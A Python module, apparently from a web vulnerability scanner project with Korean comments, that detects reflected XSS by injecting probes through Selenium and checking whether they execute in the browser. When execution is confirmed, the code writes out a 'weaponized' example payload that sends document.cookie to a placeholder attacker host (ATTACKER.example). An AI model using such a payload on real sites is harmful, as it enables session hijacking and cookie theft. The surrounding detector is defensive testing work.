"""반사형(Reflected) XSS 탐지기 (5주차).

주입한 페이로드가 응답에 어떻게 반영되는지 실제 브라우저(Selenium)로 확인한다.
단순히 문자열이 되돌아오는지가 아니라, 브라우저가 그것을 **실행 가능한 형태로
파싱/실행했는지**를 DOM 과 JS 실행 부작용으로 판정한다 (docs/vuln-scenarios.md 기준).

신호 3단계 (신뢰도 순):
  1. reflected-executed : 주입 스크립트가 실제로 실행됨 (window 마커 설정)  → 강력
  2. reflected-parsed   : 주입 태그가 DOM 요소로 파싱됨 (실행 전이지만 주입 성립) → 강함
  3. (escaped/미반영)    : 이스케이프되었거나 반영 안 됨 → 취약 아님, Finding 없음

alert() 대신 window 전역 마커를 쓰는 이유: 다이얼로그가 자동화를 멈추기 때문.
"""

from __future__ import annotations

import time
from urllib.parse import urlsplit

from ..core.finding import VULN_XSS, Evidence, Finding
from ..core.urls import set_query_param
from .base import Detector, InjectionTarget
from .xss_oracle import make_probe, make_probe_battery, drive_battery, observe
from . import xss_oracle


def _is_spa_route(url: str) -> bool:
    """URL 이 Angular 류 해시 라우트(#/...)를 담고 있나 — DOM XSS 를 라우트 뷰에서 구동."""
    return urlsplit(url).fragment.startswith("/")


class XSSDetector(Detector):
    vuln_type = VULN_XSS

    def __init__(self, settle: float = 0.6, spa_settle: float = 3.0,
                 spa_polls: int = 6) -> None:
        self.settle = settle        # 페이로드 반영 후 렌더링 대기(초)
        # SPA 해시 라우트는 라우팅→비동기 렌더가 느려 단발 settle 로는 놓친다.
        # 총 spa_settle 초를 spa_polls 번 나눠 폴링하며 오라클을 재확인한다.
        self.spa_settle = spa_settle
        self.spa_polls = spa_polls

    # --- 페이로드/마커 ------------------------------------------------------

    def _make_probe(self) -> tuple[str, str, str, str]:
        """하위호환 shim: 공용 오라클 make_probe() 결과를 (marker,tag,exec_prop,payload)로."""
        p = make_probe()
        return p.marker, p.tag, p.exec_prop, p.payload

    # --- 탐지 ---------------------------------------------------------------

    def run(self, session, target: InjectionTarget) -> list[Finding]:
        probe = make_probe()
        payload = probe.payload

        res = None  # SPA 라우트 경로는 구동 중 폴링으로 res 를 직접 채운다
        where = target.url
        try:
            if target.kind == "query":
                # 컨텍스트 배터리를 증거 기반으로 순차 구동(반영되나 실행 안 되면 다른 접두 시도).
                # drive_and_observe 가 SPA 해시라우트는 라우터 구동+폴링, 아니면 단발 — 자동.
                def _build(p):
                    return set_query_param(target.url, target.param, p.payload)
                res, won = drive_battery(session.driver, _build, make_probe_battery(),
                                         self.settle, self.spa_settle, self.spa_polls)
                if won is not None:
                    probe, payload = won, won.payload
                where = _build(probe)
            elif target.kind == "form":
                where = self._submit_form(session, target, payload)
                if self.settle:
                    time.sleep(self.settle)
            else:
                return []
        except Exception as exc:  # noqa: BLE001 - 개별 대상 실패는 기록만
            return [
                Finding(
                    vuln_type=self.vuln_type,
                    location={"url": target.url, "method": target.method, "param": target.param},
                    signal="error",
                    confidence=0.0,
                    evidence=Evidence(request=f"{target.method} {target.url} [{target.param}]",
                                      detail={"error": str(exc)[:200]}),
                )
            ]

        # 공용 오라클로 '실제 실행/파싱'을 결정론 판정(반사형=현재 로드된 페이지 관찰).
        if res is None:
            res = observe(session.driver, probe)
        if res.executed:
            signal, confidence = "reflected-executed", 0.95
        elif res.parsed:
            signal, confidence = "reflected-parsed", 0.8
        else:
            # 반영 안 됐거나 이스케이프됨 → 취약 아님 (오탐 방지: Finding 없음)
            return []

        parsed, reflected_raw, excerpt = res.parsed_count, res.reflected_raw, res.excerpt
        # 완성형 PoC: XSS 는 curl 이 아니라 '브라우저에서 실행'되는 것이 재현이다.
        # 실행이 확인된 경우, 무기화(쿠키/토큰 외부 전송) 예시 페이로드를 함께 제시.
        complete_poc = None
        if res.executed:
            weaponized = ("\"'><img src=x onerror=\""
                          "new Image().src='//ATTACKER.example/c?'+encodeURIComponent(document.cookie)\">")
            complete_poc = {
                "type": "xss",
                "browser_url": where,   # 이 URL 을 브라우저로 열면 주입 스크립트가 실행됨(실측)
                "weaponized": weaponized,
                "note": ("브라우저에서 위 URL 을 열면 주입 스크립트가 실행됨(실측: window 마커 HIT). "
                         "완성형 공격은 아래처럼 쿠키/세션 토큰을 공격자 서버로 전송한다."),
            }
        return [
            Finding(
                vuln_type=self.vuln_type,
                location={"url": target.url, "method": target.method, "param": target.param},
                signal=signal,
                confidence=confidence,
                evidence=Evidence(
                    request=f"{target.method} {where} [{target.param}]",
                    response_excerpt=excerpt,
                    detail={
                        "payload": payload,
                        "dom_parsed_count": parsed,
                        "script_executed": res.executed,
                        "raw_reflected": reflected_raw,
                        **({"complete_poc": complete_poc} if complete_poc else {}),
                    },
                ),
                repro_steps=[
                    f"{target.param} 파라미터에 페이로드 주입: {payload}",
                    f"대상 로드: {where}",
                    "DOM 파싱/스크립트 실행 여부 확인 (window 마커 / getElementsByTagName)",
                ],
            )
        ]

    # --- SPA 해시 라우트 구동 ----------------------------------------------

    def _drive_spa(self, driver, url: str, probe):
        """SPA 해시 라우트 뷰 구동+폴링 — 공용 오라클 로직에 위임(저장형과 단일 구현 공유)."""
        return xss_oracle._drive_spa_route(
            driver, url, probe, self.settle, self.spa_settle, self.spa_polls)

    # --- 폼 주입 (best-effort) ---------------------------------------------

    def _submit_form(self, session, target: InjectionTarget, payload: str) -> str:
        from selenium.webdriver.common.by import By

        page = target.page_url or target.url
        session.get(page)
        driver = session.driver
        field = driver.find_element(By.NAME, target.param)
        field.clear()
        field.send_keys(payload)
        if target.submit_selector:
            driver.find_element(By.CSS_SELECTOR, target.submit_selector).click()
        else:
            # 제출 버튼을 '클릭'해 버튼 name=value 도 본문에 실린다 — 쿼리라우팅 PHP(bWAPP 류)는
            # 핸들러가 isset($_POST['제출버튼'])로 게이트해, form.submit()(버튼 생략)로는 취약 코드가
            # 아예 안 돈다. 폼 내 제출 컨트롤을 찾아 클릭, 없으면 form.submit() 폴백(범용).
            driver.execute_script(
                "var f=arguments[0].form; if(!f){return;}"
                "var b=f.querySelector('button[type=submit],input[type=submit],"
                "input[type=image],button:not([type])');"
                "if(b){b.click();}else{f.submit();}", field)
        return driver.current_url

    # --- 근거 발췌 ----------------------------------------------------------

    @staticmethod
    def _excerpt(src: str, marker: str, span: int = 80) -> str:
        return xss_oracle._excerpt(src, marker, span)
